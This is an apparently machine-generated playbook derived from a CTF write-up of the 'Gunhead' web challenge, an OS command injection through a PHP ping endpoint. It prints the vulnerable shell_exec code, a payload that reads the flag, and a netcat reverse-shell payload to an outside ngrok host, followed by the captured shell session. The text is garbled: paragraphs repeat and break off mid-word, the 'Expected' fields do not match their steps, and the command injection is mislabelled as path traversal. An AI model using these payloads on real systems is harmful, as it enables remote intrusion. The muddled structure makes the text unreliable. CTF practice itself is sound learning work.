# Gunhead

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E1023018E073BE0E`
> Repository: siunam321/CTF-Writeups
> Original path: Cyber-Apocalypse-2023/Web/Gunhead/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Web/Gunhead/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Cyber Apocalypse 2023
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Gunhead and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, netcat, file, docker

## Phases

### enumeration: Enumeration

Home page: In this challenge, we can download a file: But before we look into the source code, let's play with the application. Status: This will show the status of the "Integer". Needs: Show what the "Integer" needs. Commands:* Oh! Looks like we can run some commands? Let's type /help: Cool! We can /clear the command prompt, /ping [device IP] to check recon system, /storage to check storage. Hmm... I can smell some OS command injection! Let's look at the source code! The web application's struc

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:08:57(HKT)]
└> file web_gunhead.zip
web_gunhead.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:08:59(HKT)]
└> unzip web_gunhead.zip
Archive:  web_gunhead.zip
   creating: web_gunhead/
   creating: web_gunhead/config/
  inflating: web_gunhead/config/fpm.conf
  inflating: web_gunhead/config/supervisord.conf
  inflating: web_gunhead/config/nginx.conf
  inflating: web_gunhead/Dockerfile
  inflating: web_gunhead/build-docker.sh
 extracting: web_gunhead/flag.txt
   creating: web_gunhead/challenge/
  inflating: web_gunhead/challenge/index.php
   creating: web_gunhead/challenge/models/
  inflating: web_gunhead/challenge/models/ReconModel.php
   creating: web_gunhead/challenge/static/
   creating: web_gunhead/challenge/static/css/
  inflating: web_gunhead/challenge/static/css/style.css
   creating: web_gunhead/challenge/static/images/
  inflating: web_gunhead/challenge/static/images/terminal.png
  inflating: web_gunhead/challenge/static/images/face.png
 extracting: web_gunhead/challenge/static/images/needs.png
  inflating: web_gunhead/challenge/static/images/back.png
  inflating: web_gunhead/challenge/static/images/figure.png
   creating: web_gunhead/challenge/static/js/
  inflating: web_gunhead/challenge/static/js/script.js
  inflating: web_gunhead/challenge/static/js/jquery.js
   creating: web_gunhead/challenge/static/fonts/
 extracting: web_gunhead/challenge/static/fonts/vt323.woff2
  inflating: web_gunhead/challenge/static/fonts/intfallplus.ttf
  inflating: web_gunhead/challenge/static/fonts/orbitron.woff
  inflating: web_gunhead/challenge/Router.php
   creating: web_gunhead/challenge/controllers/
  inflating: web_gunhead/challenge/controllers/ReconController.php
   creating: web_gunhead/challenge/views/
  inflating: web_gunhead/challenge/views/index.php
```

**Expected:** show the status of the "Integer".

### enumeration: Enumeration (command 2)

Home page: In this challenge, we can download a file: But before we look into the source code, let's play with the application. Status: This will show the status of the "Integer". Needs: Show what the "Integer" needs. Commands:* Oh! Looks like we can run some commands? Let's type /help: Cool! We can /clear the command prompt, /ping [device IP] to check recon system, /storage to check storage. Hmm... I can smell some OS command injection! Let's look at the source code! The web application's struc

```php
view('index');
    }

    public function ping($router)
    {
        $jsonBody = json_decode(file_get_contents('php://input'), true);

        if (empty($jsonBody) || !array_key_exists('ip', $jsonBody))
        {
            return $router->jsonify(['message' => 'Insufficient parameters!']);
        }

        $pingResult = new ReconModel($jsonBody['ip']);

        return $router->jsonify(['output' => $pingResult->getOutput()]);
    }
}
```

**Expected:** show the status of the "Integer".

### enumeration: Enumeration (command 3)

Home page: In this challenge, we can download a file: But before we look into the source code, let's play with the application. Status: This will show the status of the "Integer". Needs: Show what the "Integer" needs. Commands:* Oh! Looks like we can run some commands? Let's type /help: Cool! We can /clear the command prompt, /ping [device IP] to check recon system, /storage to check storage. Hmm... I can smell some OS command injection! Let's look at the source code! The web application's struc

```php
ip = $ip;
    }

    public function getOutput()
    {
        # Do I need to sanitize user input before passing it to shell_exec?
        return shell_exec('ping -c 3 '.$this->ip);
    }
}
```

**Expected:** show the status of the "Integer".

### exploitation: Exploitation

Now, let's try to ping 127.0.0.1, or localhost: Burp Suite HTTP history: When we type that command, it'll send a POST request to /api/ping, with JSON body. If there's no error, it responses us a JSON data, which is the command's output. Armed with above information, we can send that request to Burp Suite's Repeater, and inject some commands!! After some testing the || works! Nice! Now we can confirm there's a RCE vulnerability via the shell_exec! Let's read the flag! Or, you can get a shell :D P

Documented artifact:
{
    "ip":" || cat ../flag.txt"
}

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:43(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:17969 -> localhost:4444
[...]
...
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:09(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 56612
whoami;hostname;id;ip a
www
ng-gunhead-axuru-69c8bcb87c-nsl6z
uid=1000(www) gid=1000(www) groups=1000(www)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
26: eth0@if27:  mtu 1500 qdisc noqueue state UP 
    link/ether fa:1e:e5:23:24:12 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/32 scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::f81e:e5ff:fe23:2412/64 scope link 
       valid_lft forever preferred_lft forever
cat ../flag.txt
<REDACTED_FLAG>

### exploitation: Exploitation (command 2)

Now, let's try to ping 127.0.0.1, or localhost: Burp Suite HTTP history: When we type that command, it'll send a POST request to /api/ping, with JSON body. If there's no error, it responses us a JSON data, which is the command's output. Armed with above information, we can send that request to Burp Suite's Repeater, and inject some commands!! After some testing the || works! Nice! Now we can confirm there's a RCE vulnerability via the shell_exec! Let's read the flag! Or, you can get a shell :D P

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:09(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:43(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:17969 -> localhost:4444
[...]
...
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:09(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 56612
whoami;hostname;id;ip a
www
ng-gunhead-axuru-69c8bcb87c-nsl6z
uid=1000(www) gid=1000(www) groups=1000(www)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
26: eth0@if27:  mtu 1500 qdisc noqueue state UP 
    link/ether fa:1e:e5:23:24:12 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/32 scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::f81e:e5ff:fe23:2412/64 scope link 
       valid_lft forever preferred_lft forever
cat ../flag.txt
<REDACTED_FLAG>

### exploitation: Exploitation (command 3)

Now, let's try to ping 127.0.0.1, or localhost: Burp Suite HTTP history: When we type that command, it'll send a POST request to /api/ping, with JSON body. If there's no error, it responses us a JSON data, which is the command's output. Armed with above information, we can send that request to Burp Suite's Repeater, and inject some commands!! After some testing the || works! Nice! Now we can confirm there's a RCE vulnerability via the shell_exec! Let's read the flag! Or, you can get a shell :D P

Documented artifact:
{
    "ip":" || nc 0.tcp.ap.ngrok.io 17969 -e '/bin/sh'"
}

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:43(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:17969 -> localhost:4444
[...]
...
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:09(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 56612
whoami;hostname;id;ip a
www
ng-gunhead-axuru-69c8bcb87c-nsl6z
uid=1000(www) gid=1000(www) groups=1000(www)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
26: eth0@if27:  mtu 1500 qdisc noqueue state UP 
    link/ether fa:1e:e5:23:24:12 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/32 scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::f81e:e5ff:fe23:2412/64 scope link 
       valid_lft forever preferred_lft forever
cat ../flag.txt
<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Cyber-Apocalypse-2023/Web/Gunhead/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Web/Gunhead/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
